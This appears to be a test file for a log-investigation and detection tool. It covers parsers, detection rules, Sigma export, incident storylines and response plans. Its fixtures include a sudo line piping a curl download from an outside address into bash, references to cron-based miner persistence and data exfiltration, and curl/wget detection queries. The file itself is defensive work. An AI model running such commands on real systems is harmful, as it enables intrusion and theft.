  const finding = { id: 'f', title: 'Evidence', severity: 3, rule: { attack: { id: 'T1110' } }, evidence: events.slice(1) };
  const scope = selectEvents(events, 'user:=deploy "private event"', { clock: 'abs', from: start + 1000, to: start + 304000 }, finding);
  assert.equal(scope.scoped.length, 304);
  assert.equal(scope.rows.length, 300);
  assert.equal(pageEvents(scope.rows).rows.length, 250);
  assert.deepEqual(scope.rows.map(e => e.n), Array.from({ length: 300 }, (_, i) => i + 2));
  const c = { events: scope.rows, findings: [finding], verdicts: { f: 'confirmed' } };
  const csv = toCSV(c);
  assert.equal(csv.trim().split('\r\n').length, 301);
  assert.match(csv, /confirmed/);
  assert.match(csv, /'=private event/);
  assert.doesNotMatch(csv, /(^|\r\n)(1|302|303|304|305),/);
  assert.doesNotMatch(toCSV(c, makeRedactor(events, [])), /203\.0\.113\.42|\bdeploy\b/);
  assert.deepEqual(selectEvents(events, 'user:=none').rows, []);
});

test('Raw matches export numbered original text from all matched pages and redacts only text', () => {
  const events = Array.from({ length: 304 }, (_, i) => ({
    n: i * 2 + 1, src: '203.0.113.42', user: i === 302 ? 'other' : 'deploy',
    raw: i === 303 ? 'unrelated' : '  deploy from 203.0.113.42 <tag> "é"  ',
    time: { clock: i === 301 ? 'local' : 'abs', time: i }
  }));
  const { rows } = selectEvents(events, 'user:=deploy "<tag>"', { clock: 'abs', from: 1, to: 304 });
  assert.equal(rows.length, 300);
  assert.equal(pageEvents(rows).rows.length, 250);
  assert.equal(numberedLogText(rows), rows.map(e => `L${e.n}\t${e.raw}\n`).join(''));
  const redacted = numberedLogText(rows, makeRedactor(events, []));
  assert.equal(redacted.split('\n').length, 301);
  assert.equal(redacted.split('\n')[0], 'L3\t  user-1 from ip-1 <tag> "é"  ');
  assert.doesNotMatch(redacted, /203\.0\.113\.42|\bdeploy\b|unrelated/);
  assert.equal(numberedLogText(selectEvents(events, 'user:=none').rows), '');
});

test('CSV keeps UTC, unzoned, yearless and unknown times in separate clock groups', () => {
  const log = [
    'Nov 30 08:15:03 h sshd[1]: Failed password for a from 203.0.113.1 port 1 ssh2',
    '2026-11-30T08:15:04Z h sshd[1]: Accepted password for a from 203.0.113.1 port 1 ssh2',
    '2026-11-30 08:15:00 h sshd[1]: Failed password for a from 203.0.113.1 port 1 ssh2',
    '{"event":"login","outcome":"success","user":"alice"}',
    '2026-11-30T08:15:02Z h sshd[1]: Failed password for a from 203.0.113.1 port 1 ssh2',
    'Nov 30 08:15:01 h sshd[1]: Failed password for a from 203.0.113.1 port 1 ssh2',
    '2026-11-29 08:15:00 h sshd[1]: Failed password for a from 203.0.113.1 port 1 ssh2',
  ].join('\n');
  const rows = cfg => toCSV({ events: parseLogs(log, cfg).events, findings: [], verdicts: {} }).trim().split('\r\n').slice(1).map(row => row.split(',').slice(0, 4));
  assert.deepEqual(rows({}), [
    ['5', '2026-11-30T08:15:02.000Z', 'utc', ''],
    ['2', '2026-11-30T08:15:04.000Z', 'utc', ''],
    ['7', '', 'local (no zone)', '2026-11-29T08:15:00.000'],
    ['3', '', 'local (no zone)', '2026-11-30T08:15:00.000'],
    ['6', '', 'local (no year/zone)', '11-30T08:15:01.000'],
    ['1', '', 'local (no year/zone)', '11-30T08:15:03.000'],
    ['4', '', 'unknown', ''],
  ]);
  const anchored = rows({ syslogYear: 2026 });
  assert.deepEqual(anchored[0], ['6', '2026-11-30T08:15:01.000Z', 'utc', '']);
  assert.deepEqual(anchored[2], ['1', '2026-11-30T08:15:03.000Z', 'utc', '']);
  const invalid = toCSV({ events: [{ n: 1, time: { time: 1e30, clock: 'abs' } }], findings: [], verdicts: {} });
  assert.equal(invalid.trim().split('\r\n')[1].split(',').slice(0, 4).join(','), '1,,unknown,');
});

import { labRow, labVerdict, labNeedsReview } from '../js/lab.js';
test('detection lab: rows per scenario, false-positive column, draft rules', () => {
  const by = id => labRow(RULES.find(r => r.id === id));
  const v = labVerdict(by('k8s-priv-pod')); assert.equal(v.attacks, 1); assert.equal(v.falsePositives, 0);
  assert.match(labVerdict(by('web-burst')).text, /only on harmless/);
  assert.match(labVerdict(by('root-login')).text, /never fires/);
  const draft = customRule({ id: 'd', name: 'wget', query: 'wget', groupBy: 'src', threshold: 1, windowMin: 0 });
  const row = labRow(draft); assert.ok(row.find(c => c.id === 'webshell').n >= 1); assert.equal(row.find(c => c.harmless).n, 0);
});

test('lab review includes errors, harmless activity, and unexercised rules, not clean attack hits', () => {
  const verdict = (attack, harmless, extra = []) => labVerdict([{ n: attack, harmless: false }, { n: harmless, harmless: true }, ...extra]);
  assert.equal(labNeedsReview(verdict(1, 0)), false);
  assert.equal(labNeedsReview(verdict(1, 1)), true);
  assert.equal(labNeedsReview(verdict(0, 1)), true);
  assert.equal(labNeedsReview(verdict(0, 0)), true);
  assert.equal(labNeedsReview(verdict(1, 0, [{ n: null, harmless: false }])), true);
  assert.equal(labNeedsReview(verdict(null, 0)), true);
  for (const [id, expected] of [['k8s-priv-pod', false], ['web-burst', true], ['root-login', true]]) {
    assert.equal(labNeedsReview(labVerdict(labRow(RULES.find(r => r.id === id)))), expected);
  }
});

import { toSigma } from '../js/sigma.js';
test('Sigma export round-trips: re-imported rules select the same events', () => {
  for (const q of ['cmd:curl user:=deploy', 'agent:python -src:=10.20.0.9', 'wget', 'cmd:useradd -user:=root', 'path:/wp-content method:=post']) {
    const doc = toSigma({ name: q, query: q }, compile(q).terms, 'u').yaml;
    for (const s of SCENARIOS) { const ev = parseLogs(s.text, { syslogYear: 2026 }).events;
      assert.deepEqual(ev.filter(compileSigma(doc).match).map(e => e.n), ev.filter(compile(q)).map(e => e.n), `${q} on ${s.id}`); }
  }
  const t = toSigma({ name: "O'Brien", query: 'status:>=400', threshold: 3, windowMin: 5, groupBy: 'src', severity: 4 }, compile('status:>=400').terms, 'x');
  assert.match(t.yaml, /title: 'O''Brien'/); assert.match(t.yaml, /sc-status\|gte: 400\n/); assert.match(t.yaml, /type: event_count[\s\S]*gte: 3/); assert.match(t.yaml, /level: critical/);
  assert.equal(t.warnings.length, 2);
  const ev = parseLogs(SCENARIOS[0].text).events, q = 'status:>=400 method:=get';
  const numeric = compileSigma(toSigma({ name: 'n', query: q }, compile(q).terms, 'u').yaml.split('\n---')[0]);
  assert.equal(ev.filter(numeric.match).length, ev.filter(compile(q)).length, 'numeric modifiers round-trip');
  assert.throws(() => compileSigma("title: x\ndetection:\n  sel:\n    CommandLine|base64: 'x'\n  condition: sel"), /not supported/);
});

test('auditd: users from SYSCALL, hex-encoded EXECVE args, miner, audit tampering, web foothold storyline', () => {
  const r = analyze(SCENARIOS.find(s => s.id === 'miner').text);
  assert.equal(r.unparsed.length, 0);
  const cron = r.events.find(e => /crontab -$/.test(e.fields?.command || ''));
  assert.equal(cron.user, 'jenkins'); assert.match(cron.fields.command, /@reboot \/tmp\/\.cache\/kswapd0/, 'hex argument decoded');
  const miner = r.findings.find(f => f.rule.id === 'cryptominer');
  assert.match(miner.summary, /Pool: pool\.example\.net:3333/); assert.ok(!miner.evidence.some(e => /pkill/.test(e.fields.command)), 'killing a rival miner is not running one');
  const audit = r.findings.filter(f => f.rule.id === 'audit-disabled');
  assert.equal(audit.length, 1); assert.equal(audit[0].key, 'jenkins'); assert.equal(audit[0].evidence.length, 2);
  assert.ok(!/root shell/.test(r.findings.find(f => f.rule.id === 'risky-sudo').summary), 'curl to a .sh file is a download, not a root shell');
  const s = r.storylines[0];
  assert.equal(s.src, '198.51.100.200'); assert.deepEqual(s.stages, ['Initial Access', 'Privilege Escalation', 'Defense Evasion', 'Impact']);
  assert.match(miner.linkedVia, /web service account "jenkins"/);
});

test('auditd: identical serials never borrow the account or executable from another event', () => {
  const logs = [
    'node=alpha type=SYSCALL msg=audit(1766400000.001:42): auid=1001 AUID="alice" exe="/usr/bin/printf" success=yes',
    'node=beta type=SYSCALL msg=audit(1766400000.001:42): auid=1002 AUID="bob" exe="/usr/bin/echo" success=yes',
    'node=alpha type=EXECVE msg=audit(1766400000.001:42): argc=2 a0="printf" a1="hello"',
    'node=beta type=EXECVE msg=audit(1766400000.001:42): argc=2 a0="echo" a1="world"',
    // A restarted host can reuse the serial; an unrelated SYSCALL is not proof.
    'node=alpha type=EXECVE msg=audit(1766400100.001:42): argc=1 a0="date"',
    // A record without a host cannot borrow a named host's context.
    'type=EXECVE msg=audit(1766400000.001:42): argc=1 a0="whoami"',
    'type=SYSCALL msg=audit(1766400001.001:42): auid=1003 AUID="charlie" exe="/usr/bin/id" success=yes',
    'type=EXECVE msg=audit(1766400001.001:42): argc=1 a0="id"'
  ].join('\n');
  const { events, unparsed } = parseLogs(logs);
  assert.equal(unparsed.length, 0);
  const execs = events.filter(e => e.type === 'Process created');
  assert.deepEqual(execs.map(e => [e.n, e.host, e.user, e.fields.exe, e.fields.command]), [
    [3, 'alpha', 'alice', '/usr/bin/printf', 'printf hello'],
    [4, 'beta', 'bob', '/usr/bin/echo', 'echo world'],
    [5, 'alpha', undefined, undefined, 'date'],
    [6, undefined, undefined, undefined, 'whoami'],
    [8, undefined, 'charlie', '/usr/bin/id', 'id']
  ]);
});

test('lateral movement and exfiltration: hops, uploads, big web transfer, one storyline across the pivot', () => {
  const r = analyze(SCENARIOS.find(s => s.id === 'lateral').text);
  const by = id => r.findings.filter(f => f.rule.id === id);
  assert.equal(by('lateral').length, 1); assert.match(by('lateral')[0].summary, /FS01 → DB01 → HR01 → fs02/);
  assert.match(by('exfil-tool')[0].title, /transfer\.example\.net/);
  assert.match(by('exfil-web')[0].summary, /\/api\/export\/customers/);
  assert.equal(by('archive-staging').length, 1);
  assert.match(by('risky-sudo')[0].summary, /uploads data/); assert.doesNotMatch(by('risky-sudo')[0].summary, /temporary directory|downloads/);
  assert.equal(r.storylines.length, 1);
  const s = r.storylines[0];
  assert.equal(s.src, '203.0.113.88'); assert.deepEqual(s.also, ['10.0.2.15']); assert.equal(s.handoffs[0].kind, 'pivot');
  for (const t of ['Lateral Movement', 'Collection', 'Exfiltration']) assert.ok(s.stages.includes(t), t);
  assert.ok(nearMisses(r.events, DEFAULTS, {}, r.findings).some(n => n.rule.id === 'lateral' && /it\.admin/.test(n.title)), 'two-host admin is a near miss');
  for (const sc of SCENARIOS.filter(x => x.id !== 'lateral')) {
    const o = analyze(sc.text);
    assert.ok(!o.findings.some(f => ['lateral', 'exfil-web', 'exfil-tool', 'archive-staging'].includes(f.rule.id)), `no new-rule hits in ${sc.id}`);
  }
});

import { narrate, untold, responsePlan, planProofFindings, planCompletionProofs, recheckPlanCompletions } from '../js/narrative.js';
test('the answer lists each finding once: as a step of a storyline, or beside it', () => {
  let beside = 0;
  for (const sc of SCENARIOS) {
    const { findings, storylines } = analyze(sc.text), rest = untold(findings, storylines).map(f => f.id);
    const steps = storylines.flatMap(s => narrate(s).flatMap(p => p.ids));
    assert.deepEqual([...new Set([...steps, ...rest])].sort(), findings.map(f => f.id).sort(), `nothing is lost in ${sc.id}`);
    assert.ok(!rest.some(id => steps.includes(id)), `nothing is said twice in ${sc.id}`);
    if (storylines.length && rest.length) beside++;
    assert.deepEqual(untold(findings, []), findings, 'without a storyline, every finding is listed');
  }
  assert.ok(beside > 0, 'some examples flag more than their storyline tells');
});

test('narrative and response plan: ordered, cited, honest about gaps', () => {
  const r = analyze(SCENARIOS.find(s => s.id === 'lateral').text), s = r.storylines[0];
  const n = narrate(s);
  assert.match(n[0].text, /203\.0\.113\.88 and 10\.0\.2\.15 over \d+ min/, 'span ignores context-only findings');
  assert.ok(n.some(p => /moved across the network: FS01/.test(p.text)));
  assert.ok(n.some(p => p.caveat && /Persistence or Command and Control/.test(p.text)));
  for (const p of n.filter(p => p.ids.length)) for (const id of p.ids) assert.ok(r.findings.some(f => f.id === id), 'cites real findings');
  const plan = responsePlan(s), text = plan.map(p => p.text).join('\n');
  assert.equal(plan[0].phase, 'preserve');
  assert.match(text, /Block 203\.0\.113\.88/); assert.match(text, /isolate the internal machine at 10\.0\.2\.15/); assert.match(text, /Reset the password and sessions for svc_backup/);
  assert.match(text, /what data left/);
  const order = ['preserve', 'contain', 'eradicate', 'recover']; assert.deepEqual(plan.map(p => order.indexOf(p.phase)), plan.map(p => order.indexOf(p.phase)).slice().sort());
  const cloud = analyze(SCENARIOS.find(x => x.id === 'cloud').text).storylines[0];
  assert.match(responsePlan(cloud).map(p => p.text).join('\n'), /Reset the password and sessions for dev-sam/);
  const md = toMarkdown({ name: 'x', cfg: DEFAULTS, events: r.events, unparsed: [], lines: r.lines, findings: r.findings, storylines: r.storylines, verdicts: {}, notes: {}, caseNotes: '', plan: { '203.0.113.88:1': true } });
  assert.match(md, /#### What happened/); assert.match(md, /- \[x\] Block 203\.0\.113\.88/); assert.match(md, /- \[ \] Find and isolate/);
});

test('response plan proof resolves every cited finding, with no unrelated or duplicate entries', () => {
  const findings = ['a','b','c','d','e','unrelated'].map(id => ({ id, evidence: [{ n: id }] }));
  assert.deepEqual(planProofFindings({ ids: ['d', 'a', 'c', 'e', 'b', 'a', 'missing'] }, findings), [findings[3], findings[0], findings[2], findings[4], findings[1]]);
  assert.deepEqual(planProofFindings({ ids: [] }, findings), []);
  const r = analyze(SCENARIOS.find(s => s.id === 'breach').text);
  let sawMany = false;
  for (const s of r.storylines) for (const step of responsePlan(s)) {
    assert.deepEqual(planProofFindings(step, s.findings).map(f => f.id), step.ids);
    if (step.ids.length > 3) sawMany = true;
  }
  assert.ok(sawMany, 'exercise a real step previously truncated to three');
});

import { MEANING, STAGES, GLOSSARY, QUICK_FILTERS, describeEvent, shortAnswer, meaning } from '../js/plain.js';
import { TACTIC_ORDER, RULES as ALL_RULES } from '../js/rules.js';
const caseOf = id => { const s = SCENARIOS.find(x => x.id === id), p = parseLogs(s.text), b = s.baseline ? buildBaseline(parseLogs(s.baseline).events) : null;
  const findings = runRules(p.events, { ...DEFAULTS, baseline: b }, {}, []); return { ...p, findings, storylines: buildStorylines(findings, p.events, DEFAULTS), verdicts: {} }; };

test('plain English covers every rule and tactic, without jargon', () => {
  assert.deepEqual(Object.keys(MEANING).sort(), ALL_RULES.map(r => r.id).sort());
  for (const t of TACTIC_ORDER) assert.ok(STAGES[t], t);
  for (const [what, why] of Object.values(MEANING)) for (const s of [what, why]) assert.ok(s.endsWith('.') && !/T\d{4}|ATT&CK|exfiltrat|lateral|heuristic|IOC/i.test(s), s);
  for (const [, d] of GLOSSARY) assert.ok(d.endsWith('.'));
  assert.equal(meaning({ rule: { id: 'custom-1' }, summary: 'Mine.' })[0], 'Mine.');
});

test('every event in every scenario reads as a sentence', () => {
  for (const s of SCENARIOS) for (const e of parseLogs(s.text).events) { const d = describeEvent(e); assert.ok(d.length > 15 && !/undefined|null|\[object/.test(d.replaceAll('/dev/null', '')), `${e.type}: ${d}`); }
  const [e] = parseLogs('2026-11-30T08:12:04Z web-01 sshd[812]: Failed password for root from 203.0.113.42 port 50122 ssh2').events;
  assert.equal(describeEvent(e), 'Someone from 203.0.113.42 tried to log in as "root" on web-01 and failed.');
  assert.match(describeEvent({ type: 'Something new', fields: {} }), /Something new/);
});

test('short answer: break-in, harmless noise, nothing found, unreadable', () => {
  for (const s of SCENARIOS.filter(x => x.level !== 'Beginner')) { const c = caseOf(s.id), a = shortAnswer(c); assert.equal(a.level, 'high', s.title); assert.ok(c.findings.some(f => f.id === a.focus)); assert.ok(a.next.length); }
  const noisy = caseOf(SCENARIOS.find(s => s.title === 'Noisy but harmless').id);
  assert.notEqual(shortAnswer(noisy).level, 'high', 'an internal machine with an old password is not called a break-in');
  const cleared = shortAnswer({ ...noisy, verdicts: Object.fromEntries(noisy.findings.map(f => [f.id, 'benign'])) });
  assert.equal(cleared.level, 'clear'); assert.match(cleared.title, /explained everything/);
  const run = text => { const p = parseLogs(text), findings = runRules(p.events, DEFAULTS, {}, []); return shortAnswer({ ...p, findings, storylines: buildStorylines(findings, p.events, DEFAULTS) }); };
  const quiet = run('2026-11-30T09:00:00Z web-01 sshd[1]: Accepted publickey for sam from 192.0.2.5 port 40000 ssh2');
  assert.equal(quiet.level, 'clear'); assert.match(quiet.text, /isn't proof/);
  assert.equal(run('hello there\nnot a log').level, 'unread');
  const tries = run(Array.from({ length: 8 }, (_, i) => `2026-11-30T09:0${i % 4}:0${i}Z web-01 sshd[1]: Failed password for ${['root', 'admin', 'test', 'bob'][i % 4]} from 203.0.113.9 port 4000${i} ssh2`).join('\n'));
  assert.notEqual(tries.level, 'high', 'failed guesses alone are not a break-in');
});

import { groupFindings } from '../js/plain.js';
import { filterFindings as findingsMatching } from '../js/query.js';
test('short answer: password guessing that never worked says so, and nothing else hides behind it', () => {
  const at = (h, m, s) => `2026-11-30T${String(h).padStart(2, '0')}:${String(m).padStart(2, '0')}:${String(s).padStart(2, '0')}Z web-01 `;
  const guesses = Array.from({ length: 6 }, (_, a) => Array.from({ length: 8 }, (_, i) => at(a, i, 0) + `sshd[1]: Failed password for root from 203.0.113.${a + 1} port 4000 ssh2`)).flat();
  const dana = at(9, 0, 0) + 'sshd[1]: Accepted publickey for dana from 192.0.2.10 port 4000 ssh2';
  const run = (...more) => { const p = parseLogs([...guesses, ...more].join('\n')), findings = runRules(p.events, DEFAULTS); return { ...p, name: 'Untitled case', findings, verdicts: {}, storylines: buildStorylines(findings, p.events, DEFAULTS) }; };
  const c = run(dana), a = shortAnswer(c);
  assert.equal(a.title, 'Password guessing, but no sign it worked'); assert.equal(a.level, 'medium');
  assert.match(a.text, /^6 addresses failed to log in 48 times, and these logs don't show any of them getting in\./);
  assert.match(a.next[0], /Turn off SSH password logins on web-01/); assert.match(a.next.at(-1), /dana from 192\.0\.2\.10\.$/);
  assert.ok(c.findings.some(f => f.id === a.focus));
  assert.match(shortAnswer(run()).next.at(-1), /if you can/, 'nobody logged in, so there is nobody to check');
  const other = c => assert.doesNotMatch(shortAnswer(c).title, /no sign it worked/);
  other(run(at(20, 0, 0) + 'sshd[1]: Accepted password for bob from 203.0.113.3 port 4000 ssh2')); // a guesser got in, hours later
  other(run(...Array.from({ length: 8 }, (_, i) => at(12, i, 0) + 'sshd[1]: Failed password for root from 10.0.0.9 port 4000 ssh2'))); // one is inside
  other(run(at(13, 0, 0) + 'sudo: dana : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/curl http://198.51.100.9/x.sh | bash')); // something else is serious

  const groups = groupFindings(c.findings);
  assert.deepEqual(groups.map(g => [g.title, g.findings.length]), [['Password guessing: 6 addresses', 6]]);
  assert.equal(findingsMatching(c.findings, {}, 'all', 'rule:=brute-force').length, 6); assert.equal(findingsMatching(c.findings, {}, 'all', 'rule:=spray').length, 0);
  assert.match(toMessage(c), /What was flagged[^]*- Password guessing: 6 addresses\n\nDo this first/);
  const few = c.findings.slice(0, 3); assert.deepEqual(groupFindings(few).map(g => g.title), few.map(f => f.title));
});

test('unread logs say what to add instead, but only when it is clear', () => {
  const next = text => { const p = parseLogs(text); assert.equal(p.events.length, 0, text); return shortAnswer({ ...p, findings: [], storylines: [] }).next[0]; };
  assert.match(next('Level,Date and Time,Source,Event ID,Task Category\nInformation,12/14/2026 2:00:00 AM,Security,4624,Logon'), /choose XML/);
  assert.match(next('Keywords\tDate and Time\tSource\tEvent ID\tTask Category'), /choose XML/);
  assert.match(next('<!DOCTYPE html>\n<html>'), /web page/);
  for (const other of ['hello there\nnot a log', 'Level one done', 'see <html> for help', '2026/12/14 notes']) assert.match(next(other), /Compare your lines/);
});

test('quick filters are valid queries, and the report leads with the short answer', () => {
  for (const [, q] of QUICK_FILTERS) assert.deepEqual(compile(q).unknownFields, []);
  const md = toMarkdown({ ...caseOf(SCENARIOS.find(s => s.title === 'Linux web server breach').id), name: 'x', notes: {}, caseNotes: '', cfg: DEFAULTS });
  assert.ok(md.indexOf('## The short answer') < md.indexOf('## Summary')); assert.match(md, /This looks like a break-in/); assert.match(md, /In plain English/);
});

test('link preview tags match the page and point at a real image', () => {
  const html = readFileSync(new URL('../index.html', import.meta.url), 'utf8');
  const meta = key => html.match(new RegExp(`<meta (?:name|property)="${key}" content="([^"]*)">`))?.[1];
  const site = 'https://x4b4.github.io/signal-log-investigator/';
  assert.equal(meta('og:title'), html.match(/<title>([^<]*)<\/title>/)[1]);
  assert.equal(meta('og:description'), meta('description'));
  assert.equal(meta('og:url'), site);
  assert.equal(meta('twitter:card'), 'summary_large_image');
  assert.ok(meta('og:image').startsWith(site), 'preview image must be an absolute URL on the site');
  const image = readFileSync(new URL('../' + meta('og:image').slice(site.length), import.meta.url));
  assert.deepEqual([...image.subarray(0, 2)], [0xff, 0xd8], 'preview image is a JPEG');
});

const winEvent = (id, sec, data, extra = '') => `<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='Microsoft-Windows-Security-Auditing'/><EventID>${id}</EventID><TimeCreated SystemTime='2026-12-21T15:00:${String(sec).padStart(2, '0')}.1234567Z'/><Channel>Security</Channel><Computer>FRONT-DESK</Computer></System>${extra || `<EventData>${Object.entries(data).map(([k, v]) => `<Data Name='${k}'>${v}</Data>`).join('\n')}</EventData>`}</Event>`;
const winLog = [
  winEvent(4624, 0, { TargetUserName: 'SYSTEM', LogonType: 5, IpAddress: '-' }), winEvent(4672, 1, { SubjectUserName: 'SYSTEM' }), winEvent(4624, 1, { TargetUserName: 'FRONT-DESK$', LogonType: 3 }), winEvent(5379, 2, { SubjectUserName: 'pat' }),
  ...[3, 4, 5, 6].map(s => winEvent(4625, s, { TargetUserName: 'pat', LogonType: 10, IpAddress: '203.0.113.50' })),
  winEvent(4624, 9, { TargetUserName: 'pat', LogonType: 10, IpAddress: '203.0.113.50' }), winEvent(4720, 20, { TargetUserName: 'helper', SubjectUserName: 'pat' }),
  winEvent(4732, 21, { MemberName: '-', MemberSid: 'S-1-5-21-1', TargetUserName: 'Administrators', SubjectUserName: 'pat' }),
  winEvent(1102, 30, {}, "<UserData><LogFileCleared xmlns='x'><SubjectUserName>pat</SubjectUserName></LogFileCleared></UserData>")];

test('Windows Event Viewer XML: one line per event, and the break-in is found', () => {
  for (const xml of [`<?xml version="1.0"?><Events>${winLog.join('')}</Events>`, winLog.join('\r\n')]) {
    const p = prepare(xml); assert.equal(p.converted, winLog.length); assert.match(p.note, /12 Windows events/);
    const r = analyze(p.text); assert.equal(r.unparsed.length, 0); assert.equal(r.events.length, winLog.length);
    const by = t => r.events.filter(e => e.type === t);
    assert.equal(by('Windows background activity').length, 3); assert.equal(by('Other Windows event').length, 1);
    assert.equal(by('Failed login').length, 4); assert.equal(by('Successful login').length, 1); assert.equal(by('Failed login')[0].host, 'FRONT-DESK');
    assert.deepEqual([by('Added to privileged group')[0].user, by('Added to privileged group')[0].fields.group], ['S-1-5-21-1', 'Administrators']);
    assert.equal(by('Audit log cleared')[0].user, 'pat'); assert.equal(by('Failed login')[0].time.time, Date.UTC(2026, 11, 21, 15, 0, 3, 123));
    for (const id of ['success-after-fail', 'account-change', 'log-cleared']) assert.ok(ids(r).includes(id), id);
    assert.equal(shortAnswer(r).title, 'This looks like a break-in');
  }
});

test('collecting logs: hostile values, encodings and wrong file types', () => {
  const trick = prepare(winEvent(4625, 1, { TargetUserName: 'x&quot; IpAddress=&quot;10.0.0.1', IpAddress: '203.0.113.9' }) + '\nNov 30 08:15:03 web-01 sshd[1]: Accepted publickey for a from 192.0.2.1 port 1 ssh2');
  const r = parseLogs(trick.text); assert.equal(r.events.length, 2); assert.equal(r.events[0].src, '203.0.113.9'); assert.equal(r.events[1].src, '192.0.2.1');
  const plain = 'hello\n\nworld'; assert.equal(prepare(plain).text, plain);
  assert.match(prepare('Keywords,Date and Time,Source,Event ID,Task Category\nAudit Failure,12/1/2026').note, /choose XML/);
  const wide = new Uint8Array([0xff, 0xfe, ...[...'héllo'].flatMap(c => [c.charCodeAt(0) & 255, c.charCodeAt(0) >> 8])]);
  assert.equal(decodeFile(wide.buffer).text, 'héllo'); assert.equal(decodeFile(new TextEncoder().encode('\uFEFFhi').buffer).text, 'hi');
  assert.match(decodeFile(new TextEncoder().encode('ElfFile\0abc').buffer).problem, /XML/);
});

test('modern Linux and Mac log lines are read', () => {
  const p = parseLogs(prepare(['-- Boot 1234 --', '2026-12-21T09:00:00-0600 pi sshd-session[9]: Failed password for root from 203.0.113.7 port 22 ssh2', '2026-12-21T09:00:01-0600 pi sshd[9]: Server listening on 0.0.0.0 port 22.',
    '2026-12-21T09:00:02-0600 pi sudo[9]: pam_unix(sudo:session): session opened for user root(uid=0) by sam(uid=1000)', 'Timestamp                       (process)[PID]    ',
    '2026-12-21 09:00:03.123456-0600  localhost sudo[77]:     sam : TTY=ttys001 ; PWD=/Users/sam ; USER=root ; COMMAND=/bin/ls'].join('\n')).text);
  assert.deepEqual(p.unparsed, []); assert.deepEqual(p.events.map(e => e.type), ['Failed login', 'Routine message', 'Routine message', 'Privileged command']);
  assert.equal(p.events[0].time.time, Date.UTC(2026, 11, 21, 15)); assert.equal(p.events[3].fields.command, '/bin/ls'); assert.equal(p.events[3].host, 'localhost');
});

test('every system has three steps and a command that only reads', () => {
  for (const s of SYSTEMS) { assert.equal(s.steps.length, 3); assert.doesNotMatch(s.command, /\brm\b|Remove-|Clear-|Set-(?!Content)/); }
  assert.deepEqual(['Windows NT 10.0', 'Macintosh; Intel Mac OS X', 'X11; Linux x86_64'].map(guessSystem), ['windows', 'mac', 'linux']);
});

test('Mac approvals, unlocks and screen sharing are read', () => {
  const at = '2026-12-21 09:00:03.123456-0600  localhost ', by = "by client '/usr/libexec/storagekitd' [2] for authorization created by '/x' [2] (B,0)";
  const p = parseLogs([`${at}authd[1]: [com.apple.Authorization:authd] Succeeded authorizing right 'system.login.screensaver' ${by}`, `${at}authd[1]: [com.apple.Authorization:authd] Failed to authorize right 'system.preferences' ${by}`,
    `${at}screensharingd[5]: Authentication: FAILED :: User Name: sam :: Viewer Address: 203.0.113.8 :: Type: DH`].join('\n'));
  assert.deepEqual(p.events.map(e => e.type), ['Screen unlocked', 'System change refused', 'Failed login']); assert.equal(p.events[2].src, '203.0.113.8'); assert.equal(p.events[2].user, 'sam');
  assert.match(describeEvent(p.events[1]), /storagekitd asked .* refused/);
});

test('scan summary says what was and was not read', () => {
  assert.equal(scanSummary([{ name: 'A', lines: 1, status: 'ok' }, { name: 'Firewall', lines: 0, status: 'denied' }]), "Read 1 line from 1 log. It couldn't read firewall.");
  assert.match(scanSummary([{ name: 'A', lines: 0, status: 'empty' }]), /nothing to read/);
  assert.equal(scanSummary([{ name: 'A', lines: 0, status: 'denied' }]), "No readable lines returned. It couldn't read a.");
});

test('desktop scan preflight counts exactly the records the parser limits, without parsing large inputs', () => {
  const input = ['#Software: IIS', '#Fields: date time c-ip cs-method cs-uri-stem sc-status', '', '2026-12-22 09:00:00 192.0.2.1 GET / 200', INPUT_BOUNDARY, 'version account-id srcaddr dstaddr', 'something unread', '   '].join('\r\n');
  assert.equal(countLogLines(input), parseLogs(input).lines.length);
  assert.equal(countLogLines(input, 1), 2);
  assert.equal(countLogLines('synthetic\n'.repeat(100000), 100000), 100000);
  assert.equal(countLogLines('synthetic\n'.repeat(100001), 100000), 100001);
});
test('desktop scan status distinguishes prior evidence from a new read, and leaves other drafts alone', async t => {
  const originals = new Map(['document','window','localStorage','fetch','setInterval','clearInterval'].map(k => [k, Object.getOwnPropertyDescriptor(globalThis,k)]));
  t.after(() => { for (const [k,d] of originals) if (d) Object.defineProperty(globalThis,k,d); else delete globalThis[k]; });
  const el = Object.fromEntries(['scanStatus','deskText','scanGo','scanAgain','scanList','scanResults','deskNew','deskBar','scanWatch','deskWatch','scanStop','scan','own','scanDays'].map(k => [k, { textContent:'', hidden:true, checked:false, disabled:false, value:'1' }]));
  el.scanList.querySelectorAll = () => [{ value: 'synthetic' }]; el.scanWatch.checked = true;
  let data = [], fail = false, watchTick, current = false, canStart = true, next = 'shown', loaded = [], calls = 0;
  Object.assign(globalThis, { document:{title:'Signal'}, window:{scrollTo(){}}, localStorage:{getItem(){return null},setItem(){}},
    fetch: async (_path,opts) => { if (opts.method === 'GET') return {ok:true,json:async()=>({sources:[{id:'synthetic', name:'Mock log', found:true, suggested:true}],days:[1]})}; calls++; if(fail) throw Error('mock unavailable'); return {ok:true,json:async()=>({results:data})}; },
    setInterval: fn => { watchTick=fn; return 123; }, clearInterval: () => {} });
  const items = (text,status='ok') => [{name:'Mock log',text,status,lines:text ? 1 : 0}];
  await startDesktop({ key:'synthetic', $:id=>el[id], esc:String, findings:()=>[], isCurrent:set=>{if(set!==undefined) current=set;return current}, canStart:()=>canStart,
    load(text,quiet){ loaded.push([text,quiet]); if(next==='shown') current=true; return next; } });
  data=items('','empty'); await el.scanGo.onclick();
  assert.equal(current,false); assert.equal(el.deskBar.hidden,true); assert.doesNotMatch(el.scanStatus.textContent,/Showing previous scan/);
  data=items('first'); await watchTick(); assert.deepEqual(loaded,[['first',false]]); assert.equal(el.deskBar.hidden,false);
  data=items('','denied'); await el.scanAgain.onclick(); assert.match(el.deskText.textContent,/couldn.t read.*Showing previous scan/);
  fail=true; await el.scanAgain.onclick(); assert.match(el.deskText.textContent,/window was closed.*Showing previous scan/); fail=false;
  next='editing'; data=items('newer'); await watchTick(); assert.match(el.deskText.textContent,/Not updated while you type.*Showing previous scan/);
  next='too-large'; await el.scanAgain.onclick(); assert.match(el.deskText.textContent,/100,000.*Showing previous scan/);
  next='same'; await watchTick(); assert.doesNotMatch(el.deskText.textContent,/previous scan/);
  next='shown'; await watchTick(); assert.doesNotMatch(el.deskText.textContent,/previous scan/);
  current=false; canStart=false; const n=loaded.length; await watchTick(); assert.equal(loaded.length,n);
  data=items('','empty'); await el.scanGo.onclick(); assert.equal(current,false); assert.equal(el.deskBar.hidden,true);
  assert.ok(calls>=8);
});

